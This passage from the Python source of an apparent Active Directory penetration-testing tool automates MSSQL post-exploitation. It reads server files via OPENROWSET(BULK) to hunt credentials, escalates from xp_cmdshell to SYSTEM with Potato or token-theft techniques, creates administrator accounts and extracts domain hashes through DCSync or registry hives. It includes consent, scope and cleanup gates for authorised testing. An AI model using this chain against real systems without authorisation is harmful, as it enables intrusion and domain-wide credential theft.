                root, depth=DEFAULT_XP_DIRTREE_WALK_DEPTH, include_files=1
            ),
            linked_server=linked_server,
            timeout=30,
        )
        if discovery_result.success:
            rows_by_root[root] = list(discovery_result.rows or [])
    manifest = build_manifest_from_xp_dirtree_walk(
        roots=DEFAULT_XP_DIRTREE_REVIEW_ROOTS,
        rows_by_root=rows_by_root,
        metadata={"transport": "mssql_openrowset_bulk"},
    )
    entries: list[WindowsFileMapEntry] = list(manifest.get("entries") or [])
    if not entries:
        print_info(
            f"No files discovered for OPENROWSET(BULK ...) content read on {marked_host}{_link_label}."
        )
        return OpenRowsetBulkReadResult(ok=True, reason="no_entries", entry_count=0)

    workspace_dir = _get_workspace_dir(shell)
    cache_key = WindowsFileMappingService.build_cache_key(
        host=host,
        username=username,
        root_strategy="openrowset_bulk",
    )
    output_path = os.path.join(
        workspace_dir,
        shell.domains_dir,
        domain,
        "mssql",
        "sensitive",
        cache_key,
        "file_tree_map.json",
    )
    os.makedirs(os.path.dirname(output_path), exist_ok=True)
    with open(output_path, "w", encoding="utf-8") as handle:
        json.dump(
            {**manifest, "entries": [asdict(entry) for entry in entries]},
            handle,
            indent=2,
        )
    print_warning(
        f"OPENROWSET(BULK ...) content-read exposure on {marked_host}{_link_label}: "
        f"{len(entries)} file(s) reachable without command execution. Recommend "
        "revoking ADMINISTER BULK OPERATIONS from logins that do not need it."
    )

    run_root_abs = os.path.join(os.path.dirname(output_path), "phases")
    os.makedirs(run_root_abs, exist_ok=True)

    def _bulk_read_fetcher(remote_path: str, save_path: str) -> str:
        result = backend.download_file(
            domain=domain,
            username=username,
            secret=password,
            remote_path=remote_path,
            local_path=save_path,
            linked_server=linked_server,
            timeout=300,
        )
        if not result.success:
            raise RuntimeError(
                result.error_message or "OPENROWSET(BULK ...) content read failed."
            )
        return save_path

    from adscan_internal.services.smb_sensitive_phase_orchestration_service import (
        select_sensitive_scan_phases,
    )

    selected_phases = select_sensitive_scan_phases(
        shell, domain=domain, transport_label="MSSQL (OPENROWSET BULK)"
    )
    if not selected_phases:
        print_info(
            "No MSSQL OPENROWSET(BULK) credential-hunt phases selected — skipping analysis."
        )
        return OpenRowsetBulkReadResult(
            ok=True,
            reason="no_phases_selected",
            entry_count=len(entries),
            output_path=output_path,
        )

    phase_sequence = get_production_sensitive_scan_phase_sequence()
    results: list[dict[str, object]] = []

    def _run_phase(phase: str) -> dict[str, object]:
        phase_definition = get_sensitive_phase_definition(phase)
        phase_label = str(phase_definition.get("label", phase) or phase)
        if phase in {
            SMB_SENSITIVE_SCAN_PHASE_TEXT_CREDENTIALS,
            SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS,
        }:
            phase_extensions = get_sensitive_file_extensions(
                str(phase_definition.get("profile", ""))
            )
        else:
            phase_extensions = get_sensitive_phase_extensions(phase)
        selected_entries = WindowsFileMappingService.select_entries_by_extensions(
            entries=entries,
            extensions=phase_extensions,
        )
        phase_root_abs = os.path.join(run_root_abs, phase)
        loot_dir = os.path.join(phase_root_abs, "loot")
        os.makedirs(loot_dir, exist_ok=True)
        print_info(
            "Running OPENROWSET(BULK) content-read review "
            f"({mark_sensitive(phase_label, 'text')}) on {marked_host}{_link_label}."
        )

        from adscan_internal.services.share_content_retention import budget_phase_entries
        from adscan_internal.workspaces import domain_subpath

        content_state_dir = domain_subpath(
            shell._get_workspace_cwd(), shell.domains_dir, domain
        )
        from adscan_internal.services.remote_content_review import (  # noqa: PLC0415
            build_remote_content_review,
        )

        content_review = build_remote_content_review(
            phase=phase,
            loot_dir=loot_dir,
            reader=MssqlBackendContentReader(
                backend,
                domain=domain,
                username=username,
                secret=password,
                linked_server=linked_server,
            ),
            entries=selected_entries,
        )
        deferred_file_count = 0
        disk_budget_bytes = 0
        if content_review is None:
            budgeted_entries, deferred_file_count, disk_budget_bytes = budget_phase_entries(
                loot_dir, selected_entries
            )
        else:
            budgeted_entries = selected_entries

        def phase_fetcher() -> WindowsArtifactAcquisitionResult:
            file_targets = [
                (
                    entry.full_name,
                    WindowsFileMappingService.build_local_relative_path(
                        entry.full_name
                    ),
                )
                for entry in budgeted_entries
                if entry.full_name
            ]
            return WindowsArtifactAcquisitionService().acquire_files(
                file_targets=file_targets,
                download_dir=loot_dir,
                environment=policy_settings.policy_environment(shell),
                file_fetcher=_bulk_read_fetcher,
                content_review=content_review,
            )

        return (
            WindowsSensitivePhaseExecutionService()
            .execute_phase(
                shell,
                domain=domain,
                host=host,
                username=username,
                phase=phase,
                phase_label=phase_label,
                phase_root_abs=phase_root_abs,
                loot_dir=loot_dir,
                selected_entries_count=len(selected_entries),
                phase_excluded_total=0,
                fetcher=phase_fetcher,
                source_share="mssql",
                source_artifact="mssql OPENROWSET(BULK) content read",
                transport_label="MSSQL (OPENROWSET BULK)",
                content_state_dir=content_state_dir,
                deferred_file_count=deferred_file_count,
                disk_budget_bytes=disk_budget_bytes,
                content_review=content_review,
            )
            .to_dict()
        )

    for phase in phase_sequence:
        if phase not in selected_phases:
            continue
        results.append(_run_phase(phase))

    return OpenRowsetBulkReadResult(
        ok=True,
        reason="",
        entry_count=len(entries),
        output_path=output_path,
        phases_run=tuple(results),
    )


def _resolve_target_pdc_for_extraction(
    shell: MssqlShell,
    *,
    domain: str,
    target_domain: str,
    kdc_host: str | None,
    source_host: str,
    username: str,
    password: str,
    linked_server: str | None,
    xp_result: "XpCmdshellExecResult",
) -> tuple[str | None, bool]:
    """Resolve the escalation TARGET domain's own PDC IP for DA verification/DCSync.

    Factored out of :func:`run_xpcmdshell_system_escalation_followup` so BOTH
    the confirmed-membership credential handoff (step 7) AND the
    not-confirmed-but-is-DC machine-account extraction (step 7b) can consult
    the SAME cross-forest-aware PDC resolution + rescue-pivot logic, instead
    of only the confirmed branch computing it. See the caller's step 7
    docstring for the cross-forest rationale (HTB DarkZero: auth domain
    ``darkzero.htb``, target domain ``darkzero.ext``).

    Returns:
        ``(target_pdc_ip, skip_live_verification)`` -- ``target_pdc_ip`` is
        the target domain's own PDC/DC IP (or ``None`` if indeterminate);
        ``skip_live_verification`` is True when the target domain is
        confirmed unreachable from the current vantage even after the
        rescue-pivot attempt (a live re-verification there would always fail
        on network grounds, not credential validity).
    """
    from adscan_internal.models.domain import (  # noqa: PLC0415
        resolve_dc_ip,
        resolve_dc_reachability,
    )

    if target_domain != domain:
        target_domain_record = (
            getattr(shell, "domains_data", None) or {}
        ).get(target_domain) or {}
        target_pdc_ip = resolve_dc_ip(target_domain_record)
        target_dc_reachable = resolve_dc_reachability(target_domain_record)

        # Before blindly trusting a cross-domain credential/extraction attempt,
        # check whether the xp_cmdshell RCE we just proved opens a REAL route
        # to target_domain's DC that ADscan didn't have from the original
        # vantage. Gated on the operator's scan-config pivoting opt-in; a
        # pivot failure/no-candidates degrades to the skip_live_verification
        # fallback below, unchanged.
        if target_dc_reachable is False and is_pivoting_enabled(shell):
            try:
                maybe_pivot_after_xpcmdshell_success(
                    shell,
                    domain=domain,
                    host=source_host,
                    username=username,
                    password=password,
                    linked_server=linked_server,
                    identity=xp_result.execution_identity,
                )
                # The pivot may have re-enumerated trusts and refreshed
                # connectivity in domains_data -- re-read fresh rather than
                # trusting the pre-pivot snapshot above.
                target_domain_record = (
                    getattr(shell, "domains_data", None) or {}
                ).get(target_domain) or {}
                target_pdc_ip = resolve_dc_ip(target_domain_record) or target_pdc_ip
                target_dc_reachable = resolve_dc_reachability(target_domain_record)
            except Exception as pivot_exc:  # noqa: BLE001
                # Never let a pivot attempt block or crash the follow-up --
                # degrade to the existing skip_live_verification fallback below.
                telemetry.capture_exception(pivot_exc)
                print_exception(exception=pivot_exc)
    else:
        target_pdc_ip = kdc_host
        target_dc_reachable = True

    # The target domain's own DC is confirmed unreachable from the current
    # vantage -- a live Kerberos/LDAP verification or DCSync attempt against
    # it would always fail on network grounds, not credential validity.
    skip_live_verification = target_domain != domain and target_dc_reachable is False
    return target_pdc_ip, skip_live_verification


def _attempt_dc_credential_extraction(
    shell: MssqlShell,
    *,
    target_domain: str,
    target_pdc_ip: str,
    target_fqdn: str | None,
    target_label: str,
    admin_user: str,
    admin_pw: str,
) -> None:
    """Attempt the SYSTEM-on-DC machine-account/DCSync credential extraction.

    The box a SYSTEM session was just proven on IS a domain controller of
    ``target_domain``, so that session already has everything a Domain Admin
    has on it -- ``DS-Replication-Get-Changes-All`` included, via the DC's
    OWN machine account (recovered by
    :func:`extract_dc_credentials_via_system_session`'s registry-hive
    fallback), independent of whether the freshly-minted ``admin_user``
    account was confirmed to land in the domain's Administrators. ``admin_user``/``admin_pw``
    are still passed as the FIRST DCSync attempt's credential -- when they
    genuinely are in the domain's Administrators, that is the cheap, complete path; when they
    are not (an unconfirmed or genuinely-failed group add), the underlying
    extraction is conservative: a rights-denied response on that direct
    attempt does NOT match the DRSUAPI-unreachable signal, so the
    registry-hive/machine-account fallback is only reached when the direct
    attempt fails for a TRANSPORT reason (dynamic RPC firewalled), never as a
    blanket retry for an auth/rights failure. So calling this unconditionally
    for any ``is_dc`` + proven-SYSTEM case is safe -- it either succeeds via
    the minted admin, succeeds via the machine account (transport-blocked
    case), or safely no-ops (genuine rights failure), never sprays or trusts
    an unconfirmed credential downstream.

    Best-effort: never raises (mirrors the caller's per-step exception
    isolation), so a failure here never aborts the surrounding follow-up.
    """
    try:
        from adscan_internal.services.mssql_system_dc_extraction import (  # noqa: PLC0415
            extract_dc_credentials_via_system_session,
        )

        extraction = extract_dc_credentials_via_system_session(
            shell,
            domain=target_domain,
            dc_ip=target_pdc_ip,
            dc_hostname=target_fqdn or None,
            username=admin_user,
            password=admin_pw,
        )
        if extraction.success:
            print_success(
                "MSSQL SYSTEM escalation follow-up: extracted "
                f"{extraction.accounts_extracted} domain accounts "
                f"from {mark_sensitive(target_domain, 'domain')} "
                f"via {extraction.strategy}"
                + (
                    " (registry-hive fallback — DRSUAPI was "
                    "unreachable from this vantage)."
                    if extraction.strategy == "registry_hive_fallback"
                    else "."
                )
            )
            if extraction.krbtgt_found:
                from adscan_internal.services.domain_compromise_promotion import (  # noqa: PLC0415
                    CompromiseEvidence,
                    promote_to_pwned,
                )

                promote_to_pwned(
                    shell,
                    domain=target_domain,
                    evidence=CompromiseEvidence.KRBTGT_HASH_EXTRACTED,
                    username=admin_user,
                    credential=admin_pw,
                )
        elif extraction.machine_account_nt_hash and extraction.machine_account_name:
            # DCSync itself did not complete (e.g. DRSUAPI unreachable even
            # for the machine account) but the registry-hive dump DID recover
            # the DC's own machine-account hash — persist it so it is not
            # lost; it is independently useful (S4U2Self, future replication
            # attempts).
            from adscan_internal.cli.machine_account_persist import (  # noqa: PLC0415
                persist_machine_account_credential,
            )

            persist_machine_account_credential(
                shell,
                domain=target_domain,
                machine_account=extraction.machine_account_name,
                nt_hash=extraction.machine_account_nt_hash,
                dc_hostname=target_fqdn or target_label,
                credential_origin="mssql_seimpersonate_registry_dump",
                prompt_for_user_privs_after=False,
                skip_hash_cracking=True,
                verify_credential=False,
            )
            print_info_debug(
                "MSSQL SYSTEM escalation follow-up: DCSync did not "
                f"complete ({extraction.error}); persisted the "
                "recovered DC machine-account hash instead."
            )
        else:
            print_info_debug(
                "MSSQL SYSTEM escalation follow-up: SYSTEM-on-DC "
                f"credential extraction did not complete: "
                f"{extraction.error}"
            )
    except Exception as extract_exc:  # noqa: BLE001
        telemetry.capture_exception(extract_exc)
        print_exception(exception=extract_exc)


#: The relation the path engine draws for the SYSTEM step before anything ran
#: (``attack_graph_core._DEFAULT_SYSTEM_ESCALATION_RELATION``): a run records
#: onto this relation unless the technique it executed was token theft.
_SYSTEM_ESCALATION_DEFAULT_RELATION = "MssqlSeImpersonateEscalation"
_SYSTEM_ESCALATION_TOKEN_THEFT_RELATION = "MssqlTokenTheftEscalation"


def _system_escalation_relation(techniques: tuple[str, ...] | list[str]) -> str:
    """The relation an escalation outcome is recorded on.

    Token theft is the technique for a service account whose SeImpersonate was
    stripped, so a run that executed ONLY it records that relation (which then
    replaces the drawn step, see ``_build_implicit_mssql_system_escalation_overlay``);
    anything else, including a run that never got to a technique, records the
    drawn relation.
    """
    tried = [str(t or "").strip().lower() for t in techniques or () if t]
    if tried and all(t == "token_theft_chain" for t in tried):
        return _SYSTEM_ESCALATION_TOKEN_THEFT_RELATION
    return _SYSTEM_ESCALATION_DEFAULT_RELATION


@dataclass
class _SystemEscalationStepRecorder:
    """Writes every outcome of the SYSTEM-escalation step onto the drawn step.

    The path engine draws the step before it runs: a self-loop on a member server,
    the domain's BUILTIN\\Administrators on a writable DC (the minted account's
    landing). An outcome recorded on that same ``(host, relation, target)`` with
    the arrival's OS identity folds onto the drawn twin, so the route shows what
    happened (``success``, ``attempted`` with its cause, or not run with its
    reason) instead of a step that reads as never tried. One write per run.
    """

    shell: Any
    domain: str
    host_label: str
    base_notes: dict[str, Any]
    to_label: str = ""
    landing_notes: dict[str, Any] | None = None
    recorded: bool = False
    tried: bool = False

    def land(self, *, is_dc: bool, target_domain: str, target_fqdn: str) -> None:
        """Resolve where the step lands, mirroring the engine's drawing.

        On a DC the step is drawn onto the domain's Administrators (the group
        the minted account joins) and every outcome, a failed or declined one
        included, is recorded there, so it folds onto the step the route shows.
        Only when that group cannot be named does it fall back to the DC itself,
        which is also where the engine draws it in that case.
        """
        self.to_label = self.host_label
        self.landing_notes = {}
        if is_dc:
            admins = _dc_administrators_label(self.shell, target_domain)
            if admins:
                self.to_label = admins
                self.landing_notes = {
                    "target_host": self.host_label,
                    "target_host_dnshostname": target_fqdn or "",
                    "target_is_domain_controller": True,
                }

    def record(
        self,
        status: str,
        notes: dict[str, Any] | None = None,
        *,
        relation: str = _SYSTEM_ESCALATION_DEFAULT_RELATION,
    ) -> None:
        """Write one outcome. Never raises; later calls are ignored."""
        if self.recorded:
            return
        self.recorded = True
        try:
            from adscan_internal.services.attack_graph_service import (  # noqa: PLC0415
                update_edge_status_by_labels,
            )

            update_edge_status_by_labels(
                self.shell,
                self.domain,
                from_label=self.host_label,
                relation=relation,
                to_label=self.to_label or self.host_label,
                status=status,
                notes={**self.base_notes, **(self.landing_notes or {}), **(notes or {})},
            )
        except Exception as edge_exc:  # noqa: BLE001 - the record never breaks the run
            telemetry.capture_exception(edge_exc)
            print_exception(exception=edge_exc)

    def not_run(self, reason_notes: dict[str, Any]) -> None:
        """The step was deliberately not run (operator, policy, scope)."""
        self.record("theoretical", reason_notes)

    def attempted(self, reason_code: str, notes: dict[str, Any] | None = None, **kw: Any) -> None:
        """The step was tried and did not complete, with its cause."""
        self.record("attempted", {"reason_code": reason_code, **(notes or {})}, **kw)


def _operator_decline_notes(shell: Any, *, opted_out: bool) -> dict[str, Any]:
    """The not-run note for an operator's "no" to an MSSQL step.

    ``opted_out`` is the operator's standing choice (``ADSCAN_NO_MSSQL_ESCALATION``),
    recorded as a decline made before the scan; a prompt answered "no" goes
    through :func:`resolve_negative_decision`, which records who and when (or
    "awaiting approval" when nobody was there to answer).
    """
    from adscan_internal.services.operator_decisions import (  # noqa: PLC0415
        OperatorDecision,
        resolve_negative_decision,
    )

    if opted_out:
        from adscan_core.scan_policy.execution import (  # noqa: PLC0415
            REASON_OPERATOR_DECLINED,
        )

        decision = OperatorDecision(reason=REASON_OPERATOR_DECLINED)
    else:
        try:
            decision = resolve_negative_decision(shell)
        except Exception as exc:  # noqa: BLE001 - a decline is recorded either way
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            from adscan_core.scan_policy.execution import (  # noqa: PLC0415
                REASON_OPERATOR_DECLINED,
            )

            decision = OperatorDecision(reason=REASON_OPERATOR_DECLINED)
    return decision.notes()


def run_xpcmdshell_system_escalation_followup(
    shell: MssqlShell,
    *,
    domain: str,
    source_host: str,
    linked_server: str | None,
    username: str,
    password: str,
    from_label: str,
    to_label: str,
    xp_result: XpCmdshellExecResult,
    summary: dict[str, Any] | None = None,
    os_identity: str = "",
) -> None:
    """Chain a SYSTEM-escalation follow-up after a successful XpCmdshell RCE.

    Post-ex model: **only PROVEN SYSTEM inserts a derived graph edge.** After the
    attack-path ``XpCmdshell`` step confirms command execution (and keeps
    ``xp_cmdshell`` ON via ``revert=False``), this drives the already-existing
    :class:`MssqlSeImpersonateService` (GodPotato / SweetPotato / Token-Theft
    chain, linked-server aware) to escalate to ``NT AUTHORITY\\SYSTEM`` and mint a
    temporary admin. On success it records the derived escalation edge, hands the
    minted credential to the normal credential pipeline (mirrors
    :func:`run_mssql_takeover`'s pattern -- add_credential drives DCSync on a DC
    or local secrets-dump follow-ups on a member server) so the SYSTEM proof
    chains into real value instead of being a dead end, THEN removes the minted
    account while the SYSTEM session is still alive, and ALWAYS reverts the
    deferred ``xp_cmdshell`` exactly once.

    Best-effort by contract: it NEVER raises out (the terminal RCE step already
    succeeded); every path — declined consent, precondition miss, failure, or
    success — still reverts the deferred ``xp_cmdshell``.

    Args:
        shell: The MSSQL shell.
        domain: Authentication domain for the credential.
        source_host: The SOURCE MSSQL instance the RCE ran on.
        linked_server: The linked-server name when the RCE ran ``AT [link]``.
        username: Login / sAMAccountName for the connection.
        password: Password, NT hash, or ``.ccache`` path.
        from_label: The edge's source node label (kill-chain provenance).
        to_label: The edge's target node label (the escalation target).
        xp_result: The :class:`XpCmdshellExecResult` from the deferred RCE call.
        summary: The attack-path summary (accepted for parity / future eventing).
        os_identity: The OS identity lane the route's arrival yields
            (``service_account`` for a sysadmin, ``proxy`` otherwise). Recorded on
            the escalation edge, because which technique applies is a fact of that
            identity on that host, never of the SQL login. Empty when unknown.
    """
    del from_label, summary  # accepted for call-site parity; not needed here.
    from adscan_core.reporting.attack_step_reason_codes import (  # noqa: PLC0415
        ReasonCode,
    )

    target_label = to_label or source_host
    step = _SystemEscalationStepRecorder(
        shell=shell,
        domain=domain,
        host_label=target_label,
        base_notes={
            "escalated_via_linked_server": linked_server or "",
            "execution_identity": xp_result.execution_identity,
            "xp_cmdshell_os_identity": os_identity,
            "username": username,
            "target": target_label,
        },
    )
    try:
        # 1) Resolve the escalation target (DC02 in the linked-server chain)
        # FIRST: every outcome below, a decline included, is recorded on the
        # step the route draws, and on a DC that step lands on Administrators.
        target_host, target_ip, target_fqdn, is_dc, target_domain = (
            _resolve_linked_escalation_target(
                shell, domain=domain, to_label=to_label, linked_server=linked_server
            )
        )
        step.land(is_dc=is_dc, target_domain=target_domain, target_fqdn=target_fqdn)

        # 2) Consent gate (env opt-out / non-interactive money-path / prompt).
        opted_out = os.environ.get("ADSCAN_NO_MSSQL_ESCALATION") == "1"
        if not _consent_mssql_system_escalation(shell, target=target_label):
            print_info(
                "Skipping the MSSQL SYSTEM escalation follow-up; reverting the "
                "temporarily-enabled xp_cmdshell."
            )
            step.not_run(_operator_decline_notes(shell, opted_out=opted_out))
            return
        # target_ip is not needed for edge recording — the derived escalation
        # edge self-loops on target_label (see step 6 below), matching the
        # XpCmdshell self-loop's from/to labels exactly. target_fqdn IS still
        # needed: the SYSTEM-on-DC credential-extraction attempt (step 7b)
        # uses it as the DC's Kerberos SPN hostname for the DCSync SMBConfig.
        del target_ip

        # 3) Build the backend the SAME way execute_xp_cmdshell_on_instance does.
        from adscan_internal.models.domain import resolve_dc_ip  # noqa: PLC0415
        from adscan_internal.services.mssql_auth import (  # noqa: PLC0415
            resolve_mssql_ntlm_fallback_secret,
        )
        from adscan_internal.services.exploitation.mssql_seimpersonate import (  # noqa: PLC0415
            MssqlSeImpersonateService,
        )

        kdc_host = resolve_dc_ip(
            (getattr(shell, "domains_data", None) or {}).get(domain) or {}
        )
        ntlm_fallback_secret = resolve_mssql_ntlm_fallback_secret(
            shell,
            domain=domain,
            username=username,
            wire_secret=password,
            password=password,
        )
        # Multi-homed split: reachable IP for the connect, FQDN for the SPN.
        from adscan_internal.services.host_address_resolver import (  # noqa: PLC0415
            resolve_connect_and_spn,
        )

        connect_host, spn_host = resolve_connect_and_spn(
            shell, host=source_host, domain=domain, resolver_ip=kdc_host, service="mssql", probe_port=1433
        )
        backend = ImpacketMSSQLBackend(
            host=connect_host,
            domain=domain,
            kerberos_target_hostname=spn_host,
            kdc_host=kdc_host,
            ntlm_fallback_secret=ntlm_fallback_secret,
        )
        if linked_server and _refuse_linked_server_outside_scope(
            shell,
            backend,
            domain=domain,
            linked_server=linked_server,
            username=username,
            secret=password,
            action="SYSTEM escalation through a linked server",
        ):
            from adscan_core.reporting.attack_path_execution_events import (  # noqa: PLC0415
                NOT_EXECUTED_REASON_KEY,
            )
            from adscan_core.reporting.engagement_scope import (  # noqa: PLC0415
                NOT_EXECUTED_OUTSIDE_SCOPE,
            )

            step.not_run({NOT_EXECUTED_REASON_KEY: NOT_EXECUTED_OUTSIDE_SCOPE})
            return

        # 4) Minted admin identity — create-new-vs-reuse-an-owned, routed through
        # the shared SSOT (adscan_internal/services/privileged_account_provisioning.py)
        # so this follow-up offers the same operator choice the RBCD/HasSession
        # flows do, and the elevation SCOPE (the domain's Administrators on a DC vs local
        # Administrators otherwise) is decided identically everywhere — reusing
        # the SAME is_dc semantics _resolve_linked_escalation_target already
        # computed (scoped to target_domain's own DC topology, cross-forest safe).
        from adscan_internal.services.privileged_account_provisioning import (  # noqa: PLC0415
            ProvisioningAction,
            plan_privileged_account,
        )

        default_admin_user, default_admin_pw = _default_minted_identity(
            shell, domain=domain, username=username, password=password
        )
        target_domain_data = (
            getattr(shell, "domains_data", None) or {}
        ).get(target_domain) or {}
        owned_credentials = (
            target_domain_data.get("credentials")
            if isinstance(target_domain_data.get("credentials"), dict)
            else {}
        )
        # Never offer the executing connection's own principal as a "reuse"
        # candidate — it is already what is authenticating this SQL session,
        # not a distinct principal worth promoting to admin.
        from adscan_internal.services.reserved_principals import (  # noqa: PLC0415
            is_reserved_cleanup_principal,
        )

        reuse_pool = {
            str(user): str(secret or "")
            for user, secret in owned_credentials.items()
            if str(user).strip().lower() != str(username).strip().lower()
            and not is_reserved_cleanup_principal(shell, target_domain, user)
        }
        plan = plan_privileged_account(
            shell,
            domain=target_domain,
            target_host=target_host,
            default_account_name=default_admin_user,
            default_account_secret=default_admin_pw,
            domains_data=getattr(shell, "domains_data", None),
            reuse_pool=reuse_pool,
            prompt_title="MSSQL SYSTEM escalation — privileged account",
        )
        if plan.is_cancelled:
            print_info(
                "MSSQL SYSTEM escalation follow-up cancelled by operator; "
                "reverting the temporarily-enabled xp_cmdshell."
            )
            step.not_run(_operator_decline_notes(shell, opted_out=False))
            return
        admin_user = plan.account_name
        admin_pw = plan.account_secret or default_admin_pw
        create_new_account = plan.action is ProvisioningAction.CREATE_NEW

        # Which "Accounts and privileges" switch this escalation is, from what it
        # would write (decided by the resolved policy before the attack phase):
        # a NEW account on a domain controller is a temporary Tier 0 account, on
        # a member a local administrator (both deleted afterwards through the
        # SYSTEM channel or a privileged credential); an EXISTING account added to
        # the domain's Administrators keeps SDProp's mark once removed. Off: nothing runs and
        # the xp_cmdshell setting this follow-up enabled is reverted.
        from adscan_core.scan_policy.account_effects import (  # noqa: PLC0415
            EFFECT_CREATE_LOCAL_ADMIN,
            EFFECT_CREATE_TIER0_ACCOUNT,
            EFFECT_GRANT_TIER0_TO_EXISTING,
        )
        from adscan_internal.services.account_effect_gate import (  # noqa: PLC0415
            account_effect_permitted,
        )

        if create_new_account:
            mssql_effect = EFFECT_CREATE_TIER0_ACCOUNT if is_dc else EFFECT_CREATE_LOCAL_ADMIN
        else:
            mssql_effect = EFFECT_GRANT_TIER0_TO_EXISTING if is_dc else ""
        if mssql_effect and not account_effect_permitted(
            shell,
            mssql_effect,
            domain=target_domain,
            target=target_label,
            surface="mssql_system_escalation",
            mark_step=False,
        ):
            from adscan_core.reporting.attack_path_execution_events import (  # noqa: PLC0415
                NOT_EXECUTED_REASON_KEY,
            )
            from adscan_core.scan_policy.account_effects import (  # noqa: PLC0415
                ACCOUNT_EFFECTS_BY_KEY,
            )

            step.not_run(
                {
                    NOT_EXECUTED_REASON_KEY: ACCOUNT_EFFECTS_BY_KEY[mssql_effect].reason,
                    "account_effect": mssql_effect,
                }
            )
            return
        # is_dc keeps driving the connection/verification wiring below
        # (verification_domain, DCSync follow-up); the plan's elevation scope
        # is derived identically from the SAME target_host/target_domain, so
        # the two never disagree (both consume resolve_domain_controllers).

        # 5) Drive the existing escalation service (linked-server aware).
        svc = MssqlSeImpersonateService(
            backend=backend,
            domain=domain,
            username=username,
            password=password,
            # Hand the service the already-resolved reachable IP + FQDN SPN so every
            # sub-backend it builds connects to a live interface (impacket TDS cannot
            # iterate a multi-homed host's addrinfo). The service also self-resolves
            # when a caller does not pre-resolve, so both paths are correct.
            host=connect_host,
            conn_spn=spn_host,
            linked_server=linked_server,
            target_host=target_host,
            is_dc=is_dc,
            shell=shell,
            # The DC-branch Administrators (S-1-5-32-544) verification must query the
            # ESCALATION TARGET's own domain, not the auth domain — see
            # _resolve_linked_escalation_target's docstring for the cross-forest
            # rationale (target_domain is already correctly resolved there).
            verification_domain=target_domain,
        )
        if not svc.can_exploit():
            step.tried = True
            step.attempted(
                ReasonCode.PRECONDITION_MISSING.value,
                {"precondition": "seimpersonate_or_clr_unavailable"},
            )
            print_warning(
                "MSSQL SYSTEM escalation was skipped on "
                f"{mark_sensitive(target_label, 'hostname')}: the preconditions "
                "are not met on that host (SeImpersonate or CLR is unavailable), "
                "so the chain stops here without reaching SYSTEM."
            )
            return

        session = svc.session()
        try:
            step.tried = True
            if not session.setup():
                step.attempted(
                    ReasonCode.PRECONDITION_MISSING.value,
                    {"precondition": "clr_session_setup_failed"},
                )
                print_warning(
                    "MSSQL SYSTEM escalation did not run on "
                    f"{mark_sensitive(target_label, 'hostname')}: the CLR session "
                    "setup failed, so the chain stops here without reaching SYSTEM."
                )
                return
            result = session.execute_admin_user(
                admin_user, admin_pw, create_user=create_new_account
            )
            if not result.success:
                _tried = tuple(getattr(result, "techniques_tried", ()) or ())
                _fail_notes = {
                    "techniques_tried": list(_tried),
                    "fail_reason": str(result.error_message or ""),
                }
                if str(result.technique or "none") == "none":
                    step.attempted(
                        ReasonCode.ESCALATION_NOT_REACHED.value,
                        _fail_notes,
                        relation=_system_escalation_relation(_tried),
                    )
                else:
                    # SYSTEM was reached but the run stopped before the account
                    # change (its record could not be written first): the cause
                    # text is classified by the shared failure resolver.
                    step.record(
                        "attempted",
                        _fail_notes,
                        relation=_system_escalation_relation(_tried),
                    )
                marked_target = mark_sensitive(target_label, "hostname")
                print_warning(
                    "MSSQL SYSTEM escalation follow-up did not reach SYSTEM on "
                    f"{marked_target}"
                    + (f": {result.error_message}." if result.error_message else ".")
                )
                return

            # 6) PROVEN SYSTEM → record the escalation step the route draws.
            # The minted account's landing decides the outcome: the step IS
            # "SYSTEM, then the account joins the administrators". A group add
            # whose command succeeded counts (a verify that came back
            # inconclusive over a pivot still hands the credential on, so the
            # next step proves it); an add that failed did not complete the step.
            relation = (
                _SYSTEM_ESCALATION_TOKEN_THEFT_RELATION
                if result.technique == "token_theft_chain"
                else _SYSTEM_ESCALATION_DEFAULT_RELATION
            )
            _outcome_notes = {
                "created_account": admin_user if create_new_account else "",
                "technique": "mssql_" + result.technique,
                "techniques_tried": list(
                    getattr(result, "techniques_tried", ()) or (result.technique,)
                ),
                "final_identity": "NT AUTHORITY\\SYSTEM",
                "membership_confirmed": result.membership_confirmed,
            }
            if result.membership_confirmed or result.add_succeeded:
                step.record("success", _outcome_notes, relation=relation)
            else:
                step.attempted(
                    ReasonCode.ADMIN_GROUP_ADD_FAILED.value,
                    {**_outcome_notes, "fail_reason": str(result.error_message or "")},
                    relation=relation,
                )

            print_success(
                "MSSQL SYSTEM escalation follow-up reached NT AUTHORITY\\SYSTEM on "
                f"{mark_sensitive(target_label, 'hostname')} via {result.technique}."
            )

            # 7) Hand the minted credential to the NORMAL credential pipeline
            # (mirrors run_mssql_takeover's pattern) so proving SYSTEM actually
            # chains into value instead of being a dead end: add_credential
            # stores it and runs the right follow-ups itself --
            #   DC     -> host=None => DOMAIN credential; the pipeline detects
            #             Domain-Admin status and drives DCSync / flag collection.
            #   Member -> host=target_host => LOCAL credential; the pipeline
            #             decides the appropriate local secrets-dump follow-ups.
            # Only hand off when membership_confirmed -- an unverified group add
            # must never be trusted downstream as a privileged credential.
            #
            # target_domain (from step 2) may differ from the AUTH domain -- the
            # classic cross-forest linked-server chain (darkzero.htb DC01 ->
            # darkzero.ext DC02). Verifying against `domain` there sends the
            # AS-REQ to the WRONG KDC and the credential never resolves (2026-07-21
            # HTB DarkZero live bug). Resolve the credential's OWN domain's PDC IP
            # instead of reusing the auth domain's kdc_host.
            #
            # Keep the runtime membership snapshot (memberships.json) in sync with
            # this VERIFIED group add so downstream attack-path materialization
            # sees the escalation without re-enumerating -- mirrors the
            # exploits.py AddMember follow-up. Skipped for a REUSE_EXISTING
            # account (create_new_account is False): the operator already owned
            # that principal, so it was either already a member (no change to
            # record) or its membership predates this follow-up and is not
            # ADscan's to attribute/revert. DC target -> the domain's built-in
            # Administrators in target_domain (the realm the account was minted in, not
            # the auth domain); member-server target -> a per-host AdminTo edge
            # (local Administrators is host-scoped, not domain-wide).
            if result.membership_confirmed and create_new_account:
                try:
                    if is_dc:
                        from adscan_internal.services.membership_snapshot import (  # noqa: PLC0415
                            add_runtime_user_group_membership,
                        )


                        add_runtime_user_group_membership(
                            shell,
                            target_domain,
                            username=admin_user,
                            # The directory's own (possibly localized) name, so
                            # the runtime membership lands on the real node.
                            group_name=_dc_escalation_group(shell, target_domain).name,
                            source="mssql_seimpersonate_escalation",
                            evidence={
                                "action": "add_to_builtin_administrators",
                                "technique": "mssql_" + result.technique,
                                "target": target_label,
                            },
                            origin_kind="directory_write",
                            origin_technique="mssql_" + result.technique,
                            origin_relation="MssqlAdminGroupAdd",
